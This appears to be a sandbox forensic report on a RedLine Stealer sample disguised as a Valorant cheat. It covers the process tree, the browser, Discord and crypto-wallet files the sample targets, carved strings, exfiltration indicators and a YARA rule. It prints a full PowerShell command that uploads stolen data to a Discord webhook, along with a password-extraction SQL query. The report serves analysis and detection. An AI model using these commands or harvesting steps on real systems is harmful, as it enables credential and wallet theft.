# Forensic Incident Dossier: RedLine Stealer & Discord Webhook Exfiltration

**Case Reference**: `OW-2026-REDLINE-STEALER`  
**Classification**: `MALICIOUS` (Threat Score: 96/100)  
**Target Environment**: Windows 10 Pro x64 (`windows_10`)  
**SHA-256 Digest**: `8f3b21908479321587d60f5e1f0e4b78c93a8c2f4e150918efbc758372651101`  
**Framework**: .NET Framework 4.5 Executable (PE32)  
**Attack Vector**: Weaponized Discord attachment masquerading as a gaming cheat (`Valorant_HWID_Spoofer.exe`)  

---

## Executive Summary
This report analyzes a real-world specimen of RedLine Stealer detonated in OpenWare's Windows 10 sandbox environment. The sample unpacks in memory, extracts master decryption keys for Chromium and Gecko-based browsers, harvests active session cookies (Discord, Telegram, Steam), and sweeps local crypto wallet directories (`MetaMask`, `Exodus`, `Electrum`). Collected data is compressed into a zip archive in memory and exfiltrated over HTTPS directly to an attacker-controlled Discord Webhook channel.

---

## 1. Process Execution Hierarchy
```
[PID 3210] Valorant_HWID_Spoofer.exe (.NET Stealer Dropper)
  │
  ├─── Target Inspection: AppData\Local\Google\Chrome\User Data\Default\Network\Cookies
  ├─── Target Inspection: AppData\Roaming\Mozilla\Firefox\Profiles\*.default-release\logins.json
  ├─── Target Inspection: AppData\Local\Discord\Local Storage\leveldb\*.ldb (Token Carving)
  │
  └─── [PID 4502] powershell.exe (-ExecutionPolicy Bypass -Command "Invoke-RestMethod -Uri https://discord.com/api/webhooks/11223344/abcdef -Method Post -InFile $env:TEMP\loot.zip")
```

---

## 2. In-Memory Decryption & Shellcode Carving
- **DPAPI Decryption**: Calls `CryptUnprotectData` to decrypt Chromium `os_crypt.encrypted_key`.
- **Injected Memory Regions**:
  - Memory segment at `0x021B0000` flagged with `PAGE_EXECUTE_READWRITE`
  - Shannon Entropy: `7.89` (High entropy packed payload)
  - Carved Strings:
    ```
    SELECT origin_url, username_value, password_value FROM logins
    wallet.dat
    chrome.storage.local
    Authorization: Bearer mfa.
    ```

---

## 3. Exfiltration Indicators
| Destination | Method | Port | Tactic | Description |
|---|---|---|---|---|
| `discord.com/api/webhooks/...` | POST | 443 | Exfiltration over Web Service (T1567.002) | Stolen credentials zip archive upload |
| `api.telegram.org/bot...` | POST | 443 | Exfiltration over C2 Channel (T1041) | Secondary backup exfiltration beacon |

---

## 4. YARA Detection Rule
```yara
rule OpenWare_RedLine_Infostealer_Signature {
    meta:
        description = "Detects RedLine Stealer in-memory strings and Discord webhook exfiltration"
        author = "OpenWare Detection Engineering"
        date = "2026-11-15"
        severity = "Critical"
    strings:
        $s1 = "discord.com/api/webhooks/" ascii wide nocase
        $s2 = "SELECT origin_url, username_value, password_value" ascii wide
        $s3 = "wallet.dat" ascii wide
        $s4 = "os_crypt" ascii wide
    condition:
        uint16(0) == 0x5a4d and 3 of ($s*)
}
```
